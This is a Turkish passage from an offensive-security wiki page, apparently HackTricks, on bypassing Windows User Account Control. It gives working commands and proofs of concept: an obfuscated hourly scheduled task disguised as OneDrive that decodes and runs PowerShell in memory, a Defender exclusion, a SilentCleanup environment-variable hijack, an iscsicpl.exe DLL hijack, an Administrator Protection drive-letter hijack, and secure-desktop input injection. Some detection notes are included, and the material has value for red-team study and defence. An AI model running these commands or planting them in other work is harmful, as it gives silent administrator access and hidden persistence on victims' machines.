Yükseltme sonrasında kötü amaçlı yazılımlar, `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` değerini `0` olarak ayarlayarak genellikle **gelecekteki istemleri devre dışı bırakır** ve ardından ek savunma atlatma işlemleri gerçekleştirir (ör. `Add-MpPreference -ExclusionPath C:\ProgramData`) ve yüksek bütünlük düzeyinde çalışacak kalıcılık mekanizmasını yeniden oluşturur. Tipik bir kalıcılık görevi, diskte **XOR ile şifrelenmiş bir PowerShell betiği** saklar ve bunu her saat bellekte çözüp çalıştırır:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

Bu varyant da bırakıcıyı temizleyip yalnızca aşamalandırılmış yükleri bırakır; bu nedenle tespit, **`CurVer` ele geçirmesinin**, `ConsentPromptBehaviorAdmin` üzerinde oynama yapılmasının, Defender dışlaması oluşturulmasının veya PowerShell'i bellekte çözen zamanlanmış görevlerin izlenmesine bağlıdır.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>`SilentCleanup` görevi üzerinden UAC atlatma (`HKCU\Environment\windir`)

`SilentCleanup`, `cleanmgr.exe`'yi en yüksek ayrıcalıklarla başlatır ve kullanıcı ortamındaki `%windir%` değişkenini genişletir. `HKCU\Environment\windir` üzerinde denetiminiz varsa bu genişletmeyi istediğiniz bir komuta yönlendirebilir ve onay iletişim kutusu olmadan yüksek bütünlük düzeyi elde edebilirsiniz.<sup>[[8]](#references)</sup> Bu yöntemi, UACME tekniği etkin tutmaya devam ettiği ve yakın tarihli sorun takibi Windows 11 24H2'de yalnızca küçük tırnak işareti ayarlamalarının gerekebileceğini gösterdiği için, yakın tarihli derlemelerde de denemeye değer.<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

Görev bu derlemede yolu tırnak içine alıyorsa, yükü tırnak işaretiyle bitirerek yeniden deneyin (örneğin `cmd.exe"`). Testten sonra `HKCU\Environment\windir` değerini mutlaka temizleyin.

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>Daha fazla UAC atlatma

Kullanıcı Arayüzü akışlarını, COM nesnelerini veya masaüstü etkileşimini kötüye kullanan birçok klasik UAC atlatma yöntemi, kurbanla **tam etkileşimli bir oturum** gerektirir; yaygın bir `nc.exe` kabuğu veya **Oturum 0** 'da çalışan bir hizmet çoğu zaman yeterli olmaz.

Bunu çoğu zaman bir **meterpreter** oturumu kullanarak çözebilirsiniz. **Oturum** değeri **1** olan bir **sürece** geçiş yapın:

![ms-settings'i özel bir uzantıya (.thm) yönlendirin ve bu uzantıyı yükümüze eşleyin - Daha fazla UAC atlatma yöntemi: Bir meterpreter oturumu kullanarak elde edebilirsiniz. ...Oturum değerine sahip bir sürece geçiş yapın](<../../images/image (863).png>)

(_explorer.exe_ çalışmalı)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>GUI ile UAC Atlatma

Bir **GUI'ye erişiminiz varsa, UAC istemi göründüğünde kabul edebilirsiniz** ; teknik bir atlatma yöntemine gerçekten ihtiyacınız yoktur. Bu nedenle, GUI oturumu elde etmek çoğu zaman UAC'nin getirdiği pratik zorluğu aşmak için yeterlidir.

Ayrıca, birinin kullandığı bir GUI oturumu elde ederseniz (muhtemelen RDP üzerinden), buradan örneğin doğrudan **yönetici olarak** bir **cmd** **çalıştırabileceğiniz** **yönetici olarak çalışan bazı araçlar** bulunabilir UAC tarafından yeniden uyarılmadan, örneğin [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). Bu biraz daha **gizli** olabilir.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>Gürültülü kaba kuvvet UAC atlatma

Gürültü sorun değilse, [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) gibi bir araç, kullanıcı kabul edene kadar yükseltme isteğini tekrar tekrar gönderebilir.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>Kendi atlatma yönteminiz - Temel UAC atlatma metodolojisi

**UACME** 'ye bakarsanız, **birçok UAC atlatma yönteminin DLL ele geçirmeyi kötüye kullandığını** fark edersiniz (genellikle yükseltilmiş bir ikili dosyanın, saldırganın denetimindeki bir DLL'yi yazılabilir bir konumdan yüklemesini sağlayarak). DLL ele geçirme güvenlik açığını nasıl bulacağınızı öğrenmek için [bunu okuyun](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. **Otomatik yükseltilen** bir ikili dosya bulun (çalıştırıldığında yüksek bütünlük düzeyinde çalıştığını doğrulayın).
2. procmon ile **DLL ele geçirmeye** açık olabilecek "**NAME NOT FOUND**" olaylarını bulun.
3. Muhtemelen DLL'yi C:\Windows\System32 gibi bazı **korumalı konumların** içine **yazmanız** gerekecek; bu konumlarda yazma izniniz yoktur. Bunu şu yöntemlerle aşabilirsiniz:
   1. **wusa.exe**: Windows 7, 8 ve 8.1. Bu araç, CAB dosyasının içeriğini korumalı konumlara çıkarmanıza olanak tanır (çünkü araç yüksek bütünlük düzeyinde çalıştırılır).
   2. **IFileOperation**: Windows 10.
4. DLL'nizi korumalı konuma kopyalamak ve güvenlik açığı bulunan, otomatik yükseltilen ikili dosyayı çalıştırmak için bir **betik** hazırlayın.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>Başka bir UAC atlatma tekniği

Bir **otomatik yükseltilen ikili dosyanın** , **kayıt defterinden** çalıştırılacak bir **ikili dosyanın** veya **komutun** **adını/yolunu** **okumaya** çalışıp çalışmadığını izlemekten oluşur (ikili dosya bu bilgiyi **çalıştırılacak** şekilde arıyorsa bu daha ilgi çekicidir ( ikili dosya bu bilgiyi **HKCU** içinde arıyorsa).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>`SysWOW64\iscsicpl.exe` ve kullanıcı `PATH` DLL ele geçirme yöntemiyle UAC atlatma

32 bitlik `C:\Windows\SysWOW64\iscsicpl.exe`, arama sırasından yararlanılarak `iscsiexe.dll`'yi yüklemesi sağlanabilecek **otomatik yükseltilen** bir ikili dosyadır. Kötü amaçlı bir `iscsiexe.dll`'yi **kullanıcının yazabildiği** bir klasöre yerleştirip geçerli kullanıcının `PATH` değişkenini (örneğin `HKCU\Environment\Path` üzerinden) bu klasör aranacak şekilde değiştirebilirseniz, Windows, saldırganın DLL'sini yükseltilmiş `iscsicpl.exe` sürecine **UAC istemi göstermeden** yükleyebilir.<sup>[[1]](#references)[[6]](#references)</sup>

Uygulamaya yönelik notlar:
- Geçerli kullanıcı **Administrators** grubundayken UAC nedeniyle **Medium Integrity** düzeyinde çalışıyorsa bu yöntem işe yarar.
- Bu atlatma için **SysWOW64** kopyası önemlidir. **System32** kopyasını ayrı bir ikili dosya olarak ele alın ve davranışını bağımsız olarak doğrulayın.
- Bu yöntem, **otomatik yükseltme** ile **DLL arama sırası ele geçirme** tekniklerinin birleşimidir; bu nedenle diğer UAC atlatmalarında kullanılan ProcMon iş akışı, eksik DLL yüklemesini doğrulamak için de yararlıdır.

En yalın akış:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Tespit fikirleri:
- `reg add` komutunun ardından `HKCU\Environment\Path` kayıt defteri girdisine yazma işlemi yapılır ve hemen sonrasında `C:\Windows\SysWOW64\iscsicpl.exe` yürütülürse uyarı verin.
- `iscsiexe.dll` dosyasını `%TEMP%` veya `%LOCALAPPDATA%\Microsoft\WindowsApps` gibi **kullanıcı denetimindeki** konumlarda arayın.
- `iscsicpl.exe` başlatmalarını, beklenmeyen alt süreçler veya normal Windows dizinlerinin dışından yapılan DLL yüklemeleriyle ilişkilendirin.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>Ayrıca incelenmeye değer daha yeni araştırmalar

2024 sonrası bazı saldırı zincirleri artık klasik `HKCU\Software\Classes` kayıt defteri ele geçirmelerine benzemiyor. Örneğin, etkinleştirme bağlamı önbelleğinin zehirlenmesi; güvenilen kullanıcı arayüzü / otomatik yükseltilen `ctfmon.exe` gibi ikili dosyalar ve `fodhelper.exe` gibi sonraki hedefler üzerinden orta bütünlük düzeyinden yüksek bütünlük düzeyine geçmek için **sürücü eşlemesini değiştirme** ve **DLL yönlendirme** tekniklerini bir araya getirebilir. Büyük PoC'yi burada yinelemek yerine şu adresteki kısa yük örneklerine bakın:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Yönetici Koruması (önizleme): oturum başına DOS aygıt eşlemesi üzerinden sürücü harfi ele geçirme

> [!NOTE]
> Ağustos 2026 itibarıyla Microsoft, Yönetici Koruması'nı hâlâ **Insider önizlemesi** olarak belgeliyor: Ekim 2025'teki kullanıma sunma geri alındı ve daha ileri bir tarihte yapılması planlanıyor. Bu zincirleri test etmeden önce **Yönetici korumasıyla Yönetici Onay Modu** 'nun gerçekten etkin olduğunu ve cihazın yeniden başlatıldığını doğrulayın; yalnızca standart 25H2 sürüm dizesi, özelliğin etkin olduğunu kanıtlamaz.<sup>[[10]](#references)</sup>

Windows 11 25H2 önizleme derlemelerindeki `RAiLaunchAdminProcess` / UIAccess saldırı yüzeyinin tamamı için özel sayfaya bakın:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

Windows 11 25H2 “Yönetici Koruması”, oturum başına `\Sessions\0\DosDevices/<LUID>` eşlemeleriyle gölge yönetici belirteçlerini kullanır. Dizin, ilk `\??` çözümlemesinde `SeGetTokenDeviceMap` tarafından gerektiğinde oluşturulur. Saldırgan, gölge yönetici belirtecini yalnızca **SecurityIdentification** düzeyinde taklit ederse dizin, **sahibi** saldırgan olacak şekilde oluşturulur (`CREATOR OWNER` devralınır); böylece `\GLOBAL??` üzerinde önceliğe sahip sürücü harfi bağlantıları oluşturulabilir.<sup>[[7]](#references)</sup>

**Adımlar:**

1. Düşük ayrıcalıklı bir oturumdan, istem göstermeyen bir gölge yönetici `runonce.exe` süreci başlatmak için `RAiProcessRunOnce`'u çağırın.
2. Birincil belirtecini **tanımlama** belirtecine çoğaltın ve saldırganın sahipliğinde `\Sessions\0\DosDevices/<LUID>` oluşturulmasını sağlamak için `\??` açılırken bu belirteçle kimliğe bürünün.
3. Orada, saldırganın denetimindeki bir depolama konumuna işaret eden bir `C:` sembolik bağlantısı oluşturun; bu oturumdaki sonraki dosya sistemi erişimleri `C:` yolunu saldırganın yoluna çözer ve böylece istem göstermeden DLL/dosya ele geçirilmesine olanak tanır.

**PowerShell PoC (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

Önizleme ana bilgisayarlarında Administrator Protection, onayları ve hataları `Microsoft-Windows-LUA` sağlayıcısı altında **15031** ve **15032** ETW olayları olarak kaydeder. Olaylar; istekte bulunan SID'yi, uygulama yolunu, sonucu, yönetilen yönetici hesabını ve kimlik doğrulama yöntemini içerir. Bu nedenle yinelenen istismar girişimleri veya başarısız arayüz kullanımı telemetri dışında kalmaz.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>Yazılabilir paylaşımlı bellek halkası üzerinden güvenli masaüstü girdisinin iletilmesi

Orta bütünlük düzeyindeki bir kullanıcı, güvenli masaüstü yardımcısının girdi IPC'sine yazabiliyorsa bu yardımcı UAC isteminin güvenliğini zayıflatabilir. Bildirilen Steam tasarımında `IClientSecureDesktop::BStartStreaming`, `winsta0\winlogon` üzerinde SYSTEM olarak `secure_desktop_capture.exe`'yi başlatır. `Global\SecureDesktopInput_mem-IPCWrapper` nesnesini kullanıcıya `GENERIC_ALL` erişimiyle sunar; yardımcı, halka girdilerini tüketir ve güvenli masaüstünde `SendInput` çağrısını yapar. Bu, UIAccess'ten veya `PromptOnSecureDesktop` ayarını değiştirmekten farklıdır: girdi, zaten bu ortamda çalışan bir işlem tarafından iletilir. İstemcinin bu işleyiciye nasıl ulaştığını görmek için [hizmet IPC önyüklemesi](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc) bölümüne bakın. <sup>[[15]](#references)[[16]](#references)</sup>

Halkada 173 baytlık 128 yuva vardır. Yazma ve okuma sayaçları `0x414` ve `0x418` konumlarındadır; `N` yuvası ise `0x41c + 173*N` konumundadır. Düz metin için yuvanın ilk baytını `0` yapın, 40 baytlık bir Windows `INPUT` yapısını hemen sonrasına kopyalayın, ardından yazma sayacını ilerletin. Orta bütünlük düzeyindeki ve onay istemiyle karşılaşan bir yönetici için, yükseltme isteyen bir yürütülebilir dosya başlatıldıktan sonra klavyeden `Y` tuşuna basıp bırakmak, UAC'deki olumlu yanıt denetimini etkinleştirebilir; standart kullanıcı kimlik bilgileri isteyen bir istemi yanıtlayamaz. **Onay kapısı önemini korur**: yardımcı, girdiyi yalnızca kullanıcı geçerli 90 günlük yetkilendirme dönemi için `InputEnabled` istemini onayladıktan sonra iletir. Salt okunabilir/yazılabilir bir eşleme, girdinin isteme ulaştığını tek başına kanıtlamaz; kontrollü bir testten önceki ve sonraki okuma sayaçlarını karşılaştırın. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Microsoft Docs – Kullanıcı Hesabı Denetimi nasıl çalışır?](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – UAC atlatma teknikleri derlemesi](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – UAC atlatma uyumluluk tarayıcısı ve başlatıcısı](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – KONNI, PowerShell arka kapıları oluşturmak için yapay zekâyı kullanıyor](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – Operation TrueChaos: Güneydoğu Asya'daki devlet hedeflerine yönelik sıfır gün istismarı](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – Windows Administrator Protection atlatma](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – SilentCleanup göreviyle UAC'yi atlatma](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – UnifiedConsent, TabTip ve Narrator Always Notify atlatmaları](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – Yönetici koruması](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – .NET'ten Yerel Windows RPC Sunucularını Çağırma](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte, CoolClient'ı İmzalı Bir Windows Çekirdek Rootkit'iyle Geliştiriyor](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: Casusluk Yapmak, Veri Çalmak ve Dehşet Saçmak İçin Geliştirilmiş, Tamamen Tespit Edilemeyen Bir Windows Truva Atı](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – Vanayı Çevirmek](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – Vanayı Çevirme PoC'leri](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [QuickAssist UAC Atlatma orijinal PoC](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Microsoft Edge WebView2 BrowserExecutableFolder ilkesi](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – UI Access'i Kötüye Kullanarak Yönetici Korumasını Atlatma](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
